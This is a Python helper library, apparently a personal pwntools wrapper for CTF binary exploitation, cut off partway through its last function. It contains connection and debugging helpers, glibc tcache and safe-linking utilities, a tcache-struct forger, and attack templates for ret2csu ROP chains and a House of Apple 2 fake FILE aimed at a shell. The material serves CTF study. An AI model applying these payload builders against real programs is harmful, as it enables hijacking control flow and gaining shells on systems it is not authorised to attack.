# ruff: noqa: F401, F403, F405, E702
import builtins
import os
import socket
import struct
import subprocess
import sys
import time
from dataclasses import dataclass
from typing import Any, Callable, TypeAlias, overload

import importlib

from pwn import *

from Mypwn.SyscallManager import SyscallManager


# 尝试导入 pwncli 用于 IO_FILE 结构体
try:
    from pwncli import IO_FILE_plus_struct
except ImportError:
    IO_FILE_plus_struct = None



# ================= 环境检测 =================


_INIT_UNSET = object()

Unpacker: TypeAlias = Callable[[bytes], int]
Packer: TypeAlias = Callable[[int], bytes]
LogHexFunc: TypeAlias = Callable[[str, int], Any]
LogTextFunc: TypeAlias = Callable[[str], Any]
IoHandle: TypeAlias = tube
ShellFunc: TypeAlias = Callable[[], None]
PathLikeStr: TypeAlias = str | os.PathLike[str]
TargetSpec: TypeAlias = str | tuple[str, int] | list[Any]
GlibcVersion: TypeAlias = str | int | float | tuple[int, ...] | list[Any] | None


def is_wsl():
    try:
        with open("/proc/version", "r") as f:
            data = f.read().lower()
        return "microsoft" in data or "wsl" in data
    except:
        return False


def _parse_target(target):
    host, port = None, None
    if target:
        if isinstance(target, (list, tuple)):
            host, port = target[0], int(target[1])
        elif isinstance(target, str):
            parts = target.split(":") if ":" in target else target.split()
            if len(parts) >= 2:
                host, port = parts[0], int(parts[1])
    return host, port


def _resolve_binary(binary):
    return binary if binary else (context.binary.path if context.binary else None)


def _resolve_loader(ld_path: PathLikeStr | None = None, libc_path: PathLikeStr | None = None) -> str | None:
    if ld_path:
        return os.path.realpath(os.fspath(ld_path))
    if not libc_path:
        return None

    libc_dir = os.path.dirname(os.path.realpath(os.fspath(libc_path)))
    loader_candidates = []
    for name in os.listdir(libc_dir):
        if ".so" not in name:
            continue
        if not (name.startswith("ld-linux") or name.startswith("ld-musl") or name.startswith("ld-")):
            continue

        path = os.path.join(libc_dir, name)
        if os.path.isfile(path):
            loader_candidates.append(path)

    if not loader_candidates:
        return None

    loader_candidates.sort(
        key=lambda path: (
            0 if os.path.basename(path).startswith("ld-linux") else 1,
            len(os.path.basename(path)),
            os.path.basename(path),
        )
    )
    return loader_candidates[0]


def _update_exported_state(**items):
    globals().update(items)
    package_mod = sys.modules.get("Mypwn")
    if package_mod is not None:
        for key, value in items.items():
            setattr(package_mod, key, value)


def _build_io_helpers(io):
    s = lambda data: io.send(data)
    sl = lambda data: io.sendline(data)
    sa = lambda delim, data: io.sendafter(delim, data)
    sla = lambda delim, data: io.sendlineafter(delim, data)
    rcv = lambda num=4096: io.recv(num)
    rcu = lambda delim, drop=False: io.recvuntil(delim, drop)
    shell = lambda: io.interactive()
    return {
        "io": io,
        "s": s,
        "sl": sl,
        "sa": sa,
        "sla": sla,
        "rcv": rcv,
        "rcu": rcu,
        "shell": shell,
    }


def _bind_io_helpers(target_globals, io):
    helpers = _build_io_helpers(io)
    target_globals.update(helpers)
    _update_exported_state(**helpers)
    return helpers["shell"]


def _resolve_ssl_options(
    IsSSL: bool = False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context: Any = None,
    ssl_args: dict[str, Any] | None = None,
) -> tuple[bool, str | bool | None, Any, dict[str, Any] | None]:
    if ssl is None:
        ssl = IsSSL
    return ssl, sni, ssl_context, ssl_args


def _open_io(
    target=None,
    binary=None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR=False,
    IsSSL=False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> IoHandle | None:
    host, port = _parse_target(target)
    if host and port:
        ssl, sni, ssl_context, ssl_args = _resolve_ssl_options(
            IsSSL=IsSSL,
            ssl=ssl,
            sni=sni,
            ssl_context=ssl_context,
            ssl_args=ssl_args,
        )
        log.success(f"\033[36miOpen: Remote ({host}:{port})\033[0m")
        return remote(
            host,
            port,
            ssl=ssl,
            sni=sni,
            ssl_context=ssl_context,
            ssl_args=ssl_args,
        )

    bin_file = _resolve_binary(binary)
    if not bin_file:
        log.error("iOpen Failed: No binary specified!")
        return None

    log.success(f"\033[36miOpen: Local ({bin_file})\033[0m")
    env = None
    loader_path = _resolve_loader(ld_path=ld_path, libc_path=libc_path)
    if libc_path and loader_path:
        libc_dir = os.path.dirname(os.path.realpath(os.fspath(libc_path)))
        log.info(f"iOpen: Using loader {loader_path}")
        return process(
            [loader_path, "--library-path", libc_dir, os.fspath(bin_file)],
            aslr=not NOASLR,
        )

    if libc_path:
        env = os.environ.copy()
        env["LD_PRELOAD"] = str(libc_path)
    return process(bin_file, aslr=not NOASLR, env=env)


def _GDB_FUNC(target_io=None, scripts=""):
    if target_io is None:
        caller_globals = sys._getframe(1).f_globals
        target_io = caller_globals.get("io")
        if target_io is None:
            package_mod = sys.modules.get("Mypwn")
            if package_mod is not None:
                target_io = getattr(package_mod, "io", None)

    if not isinstance(target_io, process):
        log.info("GDB: Skipping (Not a local process)")
        return

    base_script = scripts + "\nrename_import ./.rename\n"

    if is_wsl():
        # 改为 nt (new-tab) 独立弹窗
        context.terminal = [
            "wt.exe",
            "nt",
            "-d",
            ".",
            "wsl.exe",
            "-d",
            "Ubuntu-24.04",
            "bash",
            "-c",
        ]
    elif os.environ.get("TMUX"):
        context.terminal = ["tmux", "split-window", "-h"]

    gdb.attach(target_io, gdbscript=base_script)


# ================= 核心封装 iopen =================


@overload
def iopen(
    target: TargetSpec | None,
    binary: PathLikeStr,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR: bool = False,
    IsSSL: bool = False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> IoHandle: ...


@overload
def iopen(
    target: TargetSpec,
    binary=None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR: bool = False,
    IsSSL: bool = False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> IoHandle: ...


@overload
def iopen(
    target: None = None,
    binary: None = None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR: bool = False,
    IsSSL: bool = False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> None: ...


def iopen(
    target: TargetSpec | None = None,
    binary: PathLikeStr | None = None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    NOASLR=False,
    IsSSL=False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> IoHandle | None:
    """
    手动建立连接，并自动注入快捷交互函数到全局。
    用法: io = iopen("127.0.0.1:9999"), iopen(target="host:443", ssl=True),
    或 io = iopen(binary="./pwn")
    """
    io = _open_io(
        target=target,
        binary=binary,
        libc_path=libc_path,
        ld_path=ld_path,
        NOASLR=NOASLR,
        IsSSL=IsSSL,
        ssl=ssl,
        sni=sni,
        ssl_context=ssl_context,
        ssl_args=ssl_args,
    )

    # 自动注入快捷函数
    if io:
        target_globals = sys._getframe(1).f_globals
        _bind_io_helpers(target_globals, io)

    return io


# ================= 初始化 Init =================


def init(
    binary_path=None,
    libc_path=None,
    ld_path: PathLikeStr | None = None,
    debug=True,
    target=_INIT_UNSET,
    IsBomb=None,
    NOASLR=False,
    IsSSL=False,
    ssl: bool | None = None,
    sni: str | bool | None = True,
    ssl_context=None,
    ssl_args=None,
) -> tuple[IoHandle | None, ELF | None, ELF | None, Callable[..., None], ShellFunc | None] | None:
    """
    默认仅初始化环境，不建立连接。
    当传入 legacy 参数 `target=` / `IsBomb=` 时，兼容旧版行为：
    自动建立连接并返回 (io, elf, libc, GDB, shell)。
    """
    # 1. 设置 Log Level
    context.log_level = "debug" if debug else "info"

    # 2. 初始化 ELF 和 Libc
    elf = None
    libc = None
    if binary_path:
        binary_path = os.path.realpath(binary_path)
        elf = ELF(binary_path)
        context.binary = elf
    if libc_path:
        libc = ELF(libc_path)

    # 3. 自动加载系统调用号
    current_arch = elf.arch if elf else context.arch
    if current_arch:
        SyscallManager.load(current_arch)

    # 4. 注入到调用者全局
    target_globals = sys._getframe(1).f_globals
    target_globals.update(
        {
            "elf": elf,
            "libc": libc,
            "GDB": _GDB_FUNC,
        }
    )
    _update_exported_state(elf=elf, libc=libc, GDB=_GDB_FUNC)
    log.success("\033[32mEnvironment Initialized (Global: elf, libc, GDB)\033[0m")

    legacy_mode = target is not _INIT_UNSET or IsBomb is not None
    if not legacy_mode:
        return None

    io = _open_io(
        target=None if target is _INIT_UNSET else target,
        binary=binary_path,
        libc_path=libc_path,
        ld_path=ld_path,
        NOASLR=NOASLR,
        IsSSL=IsSSL,
        ssl=ssl,
        sni=sni,
        ssl_context=ssl_context,
        ssl_args=ssl_args,
    )
    shell = None
    if io:
        shell = _bind_io_helpers(target_globals, io)
    else:
        target_globals["io"] = None
        target_globals["shell"] = None
        _update_exported_state(io=None, shell=None)

    return io, elf, libc, _GDB_FUNC, shell


@staticmethod
def get_log_function() -> tuple[LogHexFunc, LogTextFunc, LogTextFunc, LogTextFunc]:
    return (
        lambda msg, hexVal: success(f"\033[33m{msg} -> {hex(hexVal)}\033[0m"),
        lambda msg: success(f"\033[33m{msg}\033[0m"),
        lambda msg: info(msg),
        lambda msg: debug(msg),
        lambda msg: warning(msg),
        lambda msg: log.error(msg),
    )


@staticmethod
def get_loglevel_function() -> tuple[Callable[[], None], Callable[[], None]]:
    def setinfo():
        context.log_level = "info"

    def setdebug():
        context.log_level = "debug"

    return setinfo, setdebug


def get_static_wrappers(io):
    return (
        lambda data: io.send(data),
        lambda data: io.sendline(data),
        lambda delim, data: io.sendafter(delim, data),
        lambda delim, data: io.sendlineafter(delim, data),
        lambda num=4096, t=Timeout.default: io.recv(num, t),
        lambda delim, drop=False, t=Timeout.default: io.recvuntil(delim, drop, t),
    )


def get_dynamic_wrappers():
    return (
        lambda io, data: io.send(data),
        lambda io, data: io.sendline(data),
        lambda io, delim, data: io.sendafter(delim, data),
        lambda io, delim, data: io.sendlineafter(delim, data),
        lambda io, num=4096, t=Timeout.default: io.recv(num, t),
        lambda io, delim, drop=False, t=Timeout.default: io.recvuntil(delim, drop, t),
    )


def get_io_wrappers(io=None):
    """
    获取交互函数。
    - 如果传入 io: 返回绑定 io 的函数，用法: sla(delim, data)
    - 如果 io 为 None (IsBomb模式): 返回未绑定函数，用法: sla(io, delim, data)
    """
    if io:
        return get_static_wrappers(io)
    else:
        return get_dynamic_wrappers()


# ================= 堆工具 (Heap/Tcache) =================


def _parse_glibc_version(version: GlibcVersion) -> tuple[int, int] | None:
    if version is None:
        return None

    if isinstance(version, (tuple, list)):
        parts = [int(x) for x in version[:2]]
        if not parts:
            return None
        if len(parts) == 1:
            parts.append(0)
        return parts[0], parts[1]

    nums = []
    cur = ""
    for ch in str(version):
        if ch.isdigit():
            cur += ch
        elif cur:
            nums.append(int(cur))
            cur = ""
            if len(nums) >= 2:
                break
    if cur and len(nums) < 2:
        nums.append(int(cur))

    if not nums:
        return None
    if len(nums) == 1:
        nums.append(0)
    return nums[0], nums[1]


def _version_ge(version: GlibcVersion, major: int, minor: int) -> bool:
    parsed = _parse_glibc_version(version)
    return parsed is not None and parsed >= (major, minor)


def _version_lt(version: GlibcVersion, major: int, minor: int) -> bool:
    parsed = _parse_glibc_version(version)
    return parsed is not None and parsed < (major, minor)


def _value_mask(bits: int) -> int:
    if bits <= 0:
        raise ValueError("bits must be positive")
    return (1 << bits) - 1


def _expand_filler(filler: int | bytes | bytearray | None, size: int) -> bytes:
    if size <= 0:
        return b""
    if filler is None:
        filler_bytes = b"\x00"
    elif isinstance(filler, int):
        if not 0 <= filler <= 0xFF:
            raise ValueError("integer filler must fit in one byte")
        filler_bytes = bytes([filler])
    else:
        filler_bytes = bytes(filler)

    if not filler_bytes:
        raise ValueError("filler must not be empty")
    count = (size + len(filler_bytes) - 1) // len(filler_bytes)
    return (filler_bytes * count)[:size]


def _resolve_ptr_size(arch: str | int | None = None, ptr_size: int | None = None) -> int:
    if ptr_size is not None:
        ptr_size = int(ptr_size)
    elif arch is not None:
        arch_s = str(arch).lower()
        if arch_s in ("32", "i386", "x86"):
            ptr_size = 4
        elif arch_s in ("64", "amd64", "x86_64", "aarch64", "arm64"):
            ptr_size = 8
        else:
            raise ValueError(f"Unsupported architecture: {arch}")
    else:
        bits = int(getattr(context, "bits", 0) or 0)
        ptr_size = bits // 8 if bits else 8

    if ptr_size not in (4, 8):
        raise ValueError("ptr_size must be 4 or 8")
    return ptr_size


def safe_linking_enabled(glibc_version: GlibcVersion = None) -> bool:
    """Return whether the glibc version uses Safe-Linking for tcache/fastbin."""
    parsed = _parse_glibc_version(glibc_version)
    if parsed is None:
        return True
    return parsed >= (2, 32)


def protect_ptr(
    pos: int,
    ptr: int,
    *,
    glibc_version: GlibcVersion = None,
    page_shift: int = 12,
    bits: int = 64,
    enabled: bool | None = None,
) -> int:
    """glibc PROTECT_PTR(pos, ptr).  Old versions return ptr unchanged."""
    mask = _value_mask(bits)
    pos = int(pos) & mask
    ptr = int(ptr) & mask
    if enabled is None:
        enabled = safe_linking_enabled(glibc_version)
    if not enabled:
        return ptr
    return ((pos >> page_shift) ^ ptr) & mask


def reveal_ptr(
    pos: int,
    protected: int,
    *,
    glibc_version: GlibcVersion = None,
    page_shift: int = 12,
    bits: int = 64,
    enabled: bool | None = None,
) -> int:
    """Inverse of PROTECT_PTR when the storage address is known."""
    return protect_ptr(
        pos,
        protected,
        glibc_version=glibc_version,
        page_shift=page_shift,
        bits=bits,
        enabled=enabled,
    )


def safe_linking_encrypt(
    ptr: int,
    pos: int,
    *,
    glibc_version: GlibcVersion = None,
    page_shift: int = 12,
    bits: int = 64,
    enabled: bool | None = None,
) -> int:
    """Encode ptr as stored at pos, matching glibc safe-linking."""
    return protect_ptr(
        pos,
        ptr,
        glibc_version=glibc_version,
        page_shift=page_shift,
        bits=bits,
        enabled=enabled,
    )


def safe_linking_decrypt(
    protected: int,
    pos: int,
    *,
    glibc_version: GlibcVersion = None,
    page_shift: int = 12,
    bits: int = 64,
    enabled: bool | None = None,
) -> int:
    """Decode a protected pointer when the storage address is known."""
    return reveal_ptr(
        pos,
        protected,
        glibc_version=glibc_version,
        page_shift=page_shift,
        bits=bits,
        enabled=enabled,
    )


def safe_linking_demangle(protected: int, *, page_shift: int = 12, bits: int = 64) -> int:
    """
    Recover x from x ^ (x >> page_shift).
    This is useful for common heap-page leaks, but exact decrypt needs pos.
    """
    mask = _value_mask(bits)
    value = int(protected) & mask
    shift = page_shift
    while shift < bits:
        value ^= value >> shift
        shift <<= 1
    return value & mask


def safe_linking_decrypt_guess(protected: int, *, page_shift: int = 12, bits: int = 64) -> int:
    return safe_linking_demangle(protected, page_shift=page_shift, bits=bits)


def malloc_alignment(ptr_size: int = 8) -> int:
    return int(ptr_size) * 2


def malloc_minsize(ptr_size: int = 8) -> int:
    return int(ptr_size) * 4


def malloc_request2size(size: int, *, ptr_size: int = 8, alignment: int | None = None) -> int:
    ptr_size = int(ptr_size)
    alignment = int(alignment or malloc_alignment(ptr_size))
    minsize = malloc_minsize(ptr_size)
    mask = alignment - 1
    size = int(size)
    nb = size + ptr_size + mask
    if nb < minsize:
        return minsize
    return nb & ~mask


def tcache_tidx2csize(idx: int, *, ptr_size: int = 8, alignment: int | None = None) -> int:
    alignment = int(alignment or malloc_alignment(ptr_size))
    return int(idx) * alignment + malloc_minsize(ptr_size)


def tcache_tidx2usize(idx: int, *, ptr_size: int = 8, alignment: int | None = None) -> int:
    return tcache_tidx2csize(idx, ptr_size=ptr_size, alignment=alignment) - int(ptr_size)


def tcache_csize2tidx(
    csize: int,
    *,
    glibc_version: GlibcVersion = None,
    ptr_size: int = 8,
    alignment: int | None = None,
) -> int:
    csize = int(csize)
    alignment = int(alignment or malloc_alignment(ptr_size))
    idx = (csize - malloc_minsize(ptr_size)) // alignment
    if _version_ge(glibc_version, 2, 42) and idx >= 64:
        max_small = tcache_tidx2csize(63, ptr_size=ptr_size, alignment=alignment)
        idx = 64 + csize.bit_length() - max_small.bit_length()
    return idx


def tcache_usize2tidx(
    size: int,
    *,
    glibc_version: GlibcVersion = None,
    ptr_size: int = 8,
    alignment: int | None = None,
) -> int:
    csize = malloc_request2size(size, ptr_size=ptr_size, alignment=alignment)
    return tcache_csize2tidx(
        csize,
        glibc_version=glibc_version,
        ptr_size=ptr_size,
        alignment=alignment,
    )


def tcache_idx(
    size: int,
    *,
    is_chunk: bool = True,
    glibc_version: GlibcVersion = None,
    ptr_size: int = 8,
    alignment: int | None = None,
) -> int:
    if is_chunk:
        return tcache_csize2tidx(
            size,
            glibc_version=glibc_version,
            ptr_size=ptr_size,
            alignment=alignment,
        )
    return tcache_usize2tidx(
        size,
        glibc_version=glibc_version,
        ptr_size=ptr_size,
        alignment=alignment,
    )


@dataclass(frozen=True)
class TcacheLayout:
    glibc_version: GlibcVersion = None
    ptr_size: int = 8
    count_size: int = 2
    bins: int = 64
    count_field: str = "counts"
    endian: str = "little"
    tcache_count: int = 7

    @property
    def count_offset(self) -> int:
        return 0

    @property
    def entries_offset(self) -> int:
        return self.bins * self.count_size

    @property
    def size(self) -> int:
        return self.entries_offset + self.bins * self.ptr_size

    @property
    def safe_linking(self) -> bool:
        return safe_linking_enabled(self.glibc_version)

    @property
    def uses_num_slots(self) -> bool:
        return self.count_field == "num_slots"

    def count_addr(self, base: int, idx: int) -> int:
        return int(base) + self.count_offset + int(idx) * self.count_size

    def entry_addr(self, base: int, idx: int) -> int:
        return int(base) + self.entries_offset + int(idx) * self.ptr_size


def tcache_layout(
    glibc_version: GlibcVersion = None,
    *,
    arch: str | int | None = None,
    ptr_size: int | None = None,
    bins: int | None = None,
    count_size: int | None = None,
    count_field: str | None = None,
    endian: str = "little",
    tcache_count: int = 7,
) -> TcacheLayout:
    ptr_size = _resolve_ptr_size(arch=arch, ptr_size=ptr_size)
    parsed = _parse_glibc_version(glibc_version)

    if bins is None:
        bins = 76 if parsed is not None and parsed >= (2, 42) else 64
    if count_size is None:
        count_size = 1 if parsed is not None and parsed < (2, 30) else 2
    if count_field is None:
        count_field = "num_slots" if parsed is not None and parsed >= (2, 42) else "counts"

    if count_size not in (1, 2):
        raise ValueError("count_size must be 1 or 2")
    if endian not in ("little", "big"):
        raise ValueError("endian must be 'little' or 'big'")

    return TcacheLayout(
        glibc_version=glibc_version,
        ptr_size=ptr_size,
        count_size=int(count_size),
        bins=int(bins),
        count_field=count_field,
        endian=endian,
        tcache_count=int(tcache_count),
    )


class TcachePerThreadStruct:
    def __init__(
        self,
        data: bytes | bytearray | None = None,
        *,
        glibc_version: GlibcVersion = None,
        arch: str | int | None = None,
        ptr_size: int | None = None,
        bins: int | None = None,
        count_size: int | None = None,
        count_field: str | None = None,
        endian: str = "little",
        tcache_count: int = 7,
        filler: int | bytes | bytearray | None = b"\x00",
    ):
        self.layout = tcache_layout(
            glibc_version,
            arch=arch,
            ptr_size=ptr_size,
            bins=bins,
            count_size=count_size,
            count_field=count_field,
            endian=endian,
            tcache_count=tcache_count,
        )
        self.filler = filler
        if data is None:
            self.data = bytearray(_expand_filler(filler, self.layout.size))
        else:
            self.data = bytearray(data)
            if len(self.data) < self.layout.size:
                self.data.extend(_expand_filler(filler, self.layout.size - len(self.data)))

    @classmethod
    def blank(cls, **kwargs) -> "TcachePerThreadStruct":
        return cls(None, **kwargs)

    @classmethod
    def from_bytes(cls, data: bytes | bytearray, **kwargs) -> "TcachePerThreadStruct":
        return cls(data, **kwargs)

    def copy(self) -> "TcachePerThreadStruct":
        other = object.__new__(self.__class__)
        other.layout = self.layout
        other.filler = self.filler
        other.data = bytearray(self.data)
        return other

    def fill(self, filler: int | bytes | bytearray | None = None) -> "TcachePerThreadStruct":
        if filler is not None:
            self.filler = filler
        self.data[:] = _expand_filler(self.filler, len(self.data))
        return self

    def __len__(self) -> int:
        return len(self.data)

    def __bytes__(self) -> bytes:
        return self.pack()

    def __getitem__(self, idx: int) -> dict[str, int]:
        return {"count": self.get_count(idx), "entry": self.get_entry(idx)}

    def __setitem__(self, idx: int, value: dict[str, int] | tuple[int, int] | list[int]):
        if isinstance(value, dict):
            self.set_bin(idx, count=value.get("count"), entry=value.get("entry"))
        else:
            count, entry = value
            self.set_bin(idx, count=count, entry=entry)

    @property
    def size(self) -> int:
        return self.layout.size

    def pack(self, *, trim: bool = False) -> bytes:
        if trim:
            return bytes(self.data[: self.layout.size])
        return bytes(self.data)

    def _resolve_idx(
        self,
        idx: int | None = None,
        *,
        chunk_size: int | None = None,
        request_size: int | None = None,
    ) -> int:
        supplied = sum(x is not None for x in (idx, chunk_size, request_size))
        if supplied != 1:
            raise ValueError("pass exactly one of idx, chunk_size, or request_size")
        if idx is None and chunk_size is not None:
            idx = tcache_csize2tidx(
                chunk_size,
                glibc_version=self.layout.glibc_version,
                ptr_size=self.layout.ptr_size,
            )
        elif idx is None and request_size is not None:
            idx = tcache_usize2tidx(
                request_size,
                glibc_version=self.layout.glibc_version,
                ptr_size=self.layout.ptr_size,
            )

        idx = int(idx)
        if idx < 0 or idx >= self.layout.bins:
            raise IndexError(f"tcache bin index out of range: {idx}")
        return idx

    def count_offset(
        self,
        idx: int | None = None,
        *,
        chunk_size: int | None = None,
        request_size: int | None = None,
    ) -> int:
        idx = self._resolve_idx(idx, chunk_size=chunk_size, request_size=request_size)
        return self.layout.count_offset + idx * self.layout.count_size

    def entry_offset(
        self,
        idx: int | None = None,
        *,
        chunk_size: int | None = None,
        request_size: int | None = None,
    ) -> int:
        idx = self._resolve_idx(idx, chunk_size=chunk_size, request_size=request_size)
        return self.layout.entries_offset + idx * self.layout.ptr_size

    def get_count(
        self,
        idx: int | None = None,
        *,
        chunk_size: int | None = None,
        request_size: int | None = None,
    ) -> int:
        off = self.count_offset(idx, chunk_size=chunk_size, request_size=request_size)
        raw = self.data[off : off + self.layout.count_size]
        return int.from_bytes(raw, self.layout.endian)

    def set_count(
        self,
        idx: int | None = None,
        count: int | None = None,
        *,
        chunk_size: int | None = None,
        request_size: int | None = None,
    ) -> "TcachePerThreadStruct":
        if count is None:
            raise ValueError("count is required")
        off = self.count_offset(idx, chunk_size=chunk_size, request_size=request_size)
        max_count = 1 << (8 * self.layout.count_size)
        if not 0 <= int(count) < max_count:
            raise ValueError(f"count does not fit in {self.layout.count_size} byte(s)")
        self.data[off : off + self.layout.count_size] = int(count).to_bytes(
            self.layout.count_size, self.layout.endian
        )
        return self

    def get_entry(
        self,
        idx: int | None = None,
        *,
        chunk_size: int | None = None,
        request_size: int | None = None,
        reveal: bool = False,
        pos: int | None = None,
    ) -> int:
        off = self.entry_offset(idx, chunk_size=chunk_size, request_size=request_size)
        raw = self.data[off : off + self.layout.ptr_size]
        value = int.from_bytes(raw, self.layout.endian)
        if reveal:
            if pos is None:
                raise ValueError("pos is required to reveal a protected pointer")
            value = reveal_ptr(
                pos,
                value,
                glibc_version=self.layout.glibc_version,
                bits=self.layout.ptr_size * 8,
            )
        return value

    def set_entry(
        self,
        idx: int | None = None,
        entry: int | None = None,
        *,
        chunk_size: int | None = None,
        request_size: int | None = None,
        protect: bool = False,
        pos: int | None = None,
    ) -> "TcachePerThreadStruct":
        if entry is None:
            raise ValueError("entry is required")
        off = self.entry_offset(idx, chunk_size=chunk_size, request_size=request_size)
        value = int(entry)
        if protect:
            if pos is None:
                raise ValueError("pos is required to protect a pointer")
            value = protect_ptr(
                pos,
                value,
                glibc_version=self.layout.glibc_version,
                bits=self.layout.ptr_size * 8,
            )
        mask = _value_mask(self.layout.ptr_size * 8)
        self.data[off : off + self.layout.ptr_size] = (value & mask).to_bytes(
            self.layout.ptr_size, self.layout.endian
        )
        return self

    def set_bin(
        self,
        idx: int | None = None,
        *,
        count: int | None = None,
        entry: int | None = None,
        chunk_size: int | None = None,
        request_size: int | None = None,
        protect_entry: bool = False,
        entry_pos: int | None = None,
    ) -> "TcachePerThreadStruct":
        idx = self._resolve_idx(idx, chunk_size=chunk_size, request_size=request_size)
        if count is not None:
            self.set_count(idx, count)
        if entry is not None:
            self.set_entry(idx, entry, protect=protect_entry, pos=entry_pos)
        return self

    def items(self):
        for idx in range(self.layout.bins):
            yield idx, self.get_count(idx), self.get_entry(idx)


def edit_tcache_perthread(
    data: bytes | bytearray | None = None,
    idx: int | None = None,
    *,
    count: int | None = None,
    entry: int | None = None,
    chunk_size: int | None = None,
    request_size: int | None = None,
    glibc_version: GlibcVersion = None,
    arch: str | int | None = None,
    ptr_size: int | None = None,
    bins: int | None = None,
    count_size: int | None = None,
    count_field: str | None = None,
    endian: str = "little",
    filler: int | bytes | bytearray | None = b"\x00",
    protect_entry: bool = False,
    entry_pos: int | None = None,
    trim: bool = False,
) -> bytes:
    tc = TcachePerThreadStruct(
        data,
        glibc_version=glibc_version,
        arch=arch,
        ptr_size=ptr_size,
        bins=bins,
        count_size=count_size,
        count_field=count_field,
        endian=endian,
        filler=filler,
    )
    tc.set_bin(
        idx,
        count=count,
        entry=entry,
        chunk_size=chunk_size,
        request_size=request_size,
        protect_entry=protect_entry,
        entry_pos=entry_pos,
    )
    return tc.pack(trim=trim)


def write_tcache(
    entries: dict[int, int | dict[str, int] | tuple[int, int] | list[int]],
    data: bytes | bytearray | None = None,
    *,
    glibc_version: GlibcVersion = None,
    arch: str | int | None = None,
    ptr_size: int | None = None,
    bins: int | None = None,
    count_size: int | None = None,
    count_field: str | None = None,
    endian: str = "little",
    filler: int | bytes | bytearray | None = b"\x00",
    count: int | None = None,
    key: str = "request",
    trim: bool = True,
) -> bytes:
    """Build or patch a tcache_perthread_struct with a compact size->entry map.

    Default keys are malloc request sizes, so write_tcache({0x18: addr})
    writes the 0x20 chunk bin on amd64.  Use key="chunk" or key="idx"
    when the dict keys are chunk sizes or raw tcache indexes.
    """
    if arch is None and ptr_size is None:
        ptr_size = 8

    tc = TcachePerThreadStruct(
        data,
        glibc_version=glibc_version,
        arch=arch,
        ptr_size=ptr_size,
        bins=bins,
        count_size=count_size,
        count_field=count_field,
        endian=endian,
        filler=filler,
    )

    default_count = count
    if default_count is None:
        default_count = tc.layout.tcache_count - 1 if tc.layout.uses_num_slots else 1

    key = key.lower()
    for size, value in entries.items():
        entry = value
        entry_count = default_count

        if isinstance(value, dict):
            entry = value.get("entry", value.get("target", value.get("addr")))
            entry_count = value.get("count", default_count)
            if entry is None:
                raise ValueError("tcache entry dict needs 'entry', 'target', or 'addr'")
        elif isinstance(value, (tuple, list)):
            if len(value) != 2:
                raise ValueError("tuple/list tcache entry must be (entry, count)")
            entry, entry_count = value

        if key in ("request", "req", "user", "usize", "size"):
            tc.set_bin(request_size=size, count=entry_count, entry=entry)
        elif key in ("chunk", "csize"):
            tc.set_bin(chunk_size=size, count=entry_count, entry=entry)
        elif key in ("idx", "index", "bin"):
            tc.set_bin(size, count=entry_count, entry=entry)
        else:
            raise ValueError("key must be 'request', 'chunk', or 'idx'")

    return tc.pack(trim=trim)


# ================= 工具 (Tool) =================


class Tool:
    @staticmethod
    def get_arch_packer(elf: ELF | None) -> tuple[Unpacker, Packer, int]:
        """返回 unpk, dopk, word_size"""
        if not elf:
            return (lambda x: 0), (lambda x: b""), 0
        if elf.arch == "i386":
            return (lambda x: u32(x.ljust(4, b"\x00"))), (lambda x: p32(x)), 4
        elif elf.arch == "amd64":
            return (lambda x: u64(x.ljust(8, b"\x00"))), (lambda x: p64(x)), 8
        return (lambda x: 0), (lambda x: b""), 0

    @staticmethod
    def get_byte_packer() -> tuple[Callable[[int], bytes], Callable[[bytes, int], int]]:
        """
        return
            int_to_byte: lambda function,
            byte_to_int: lambda function
        """
        return lambda int_val: str(int_val).encode(), lambda byte_val, k=16: int(
            byte_val.decode(), k
        )


# ================= 攻击板子 (Template) =================
class Template:
    @staticmethod
    def tcache_safelink(target_addr, tcache_addr, glibc_version: GlibcVersion = None):
        """计算 Tcache Key 异或保护"""
        return safe_linking_encrypt(target_addr, tcache_addr, glibc_version=glibc_version)

    @staticmethod
    def tcache_safeunlink(protected, tcache_addr, glibc_version: GlibcVersion = None):
        """还原已知存储地址的 Safe-Linking 指针"""
        return safe_linking_decrypt(protected, tcache_addr, glibc_version=glibc_version)

    @staticmethod
    def csu_gadget(csu_front, csu_end, call_target, rdi=0, rsi=0, rdx=0):
        """Ret2CSU 板子"""
        # csu_end: pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
        # csu_front: mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12+rbx*8]
        payload = flat(
            [
                csu_end,
                0,
                1,
                call_target,
                rdx,
                rsi,
                rdi,
                csu_front,
                b"A" * 56,  # 填充
            ]
        )
        return payload

    @staticmethod
    def house_of_apple2(addr, _IO_wfile_jumps, RIP):
        """
        House of Apple 2 (All in One)
        addr: 伪造 FILE 结构体的起始地址 (通常在堆上)
        _IO_wfile_jumps: libc 中 _IO_wfile_jumps 的地址
        RIP: 想要劫持执行流的目标地址
        """
        if not IO_FILE_plus_struct:
            log.error("Need 'pwncli' installed for House of Apple!")
            return b""

        # 0xe0 是 wide_data 偏移, 再加 0xe0 是 wide_vtable 偏移
        wide_data_entry = addr + 0xE0
        wide_data_vtable_entry = addr + 0xE0 + 0xE0

        # 1. 构造 Main FILE
        fake_IO_FILE = IO_FILE_plus_struct()
        fake_IO_FILE.flags = u64(b" sh".ljust(8, b"\x00"))  # 配合 system 使用
        fake_IO_FILE._mode = 0
        fake_IO_FILE._IO_write_ptr = 1
        fake_IO_FILE._IO_write_base = 0
        fake_IO_FILE.vtable = _IO_wfile_jumps
        fake_IO_FILE._wide_data = wide_data_entry
        fake_IO_FILE._lock = wide_data_entry
        payload = bytes(fake_IO_FILE)

        # 2. 构造 Wide Data Vtable 指针
        pad = flat([b"\x00" * 0xE0, wide_data_vtable_entry])
        payload += pad

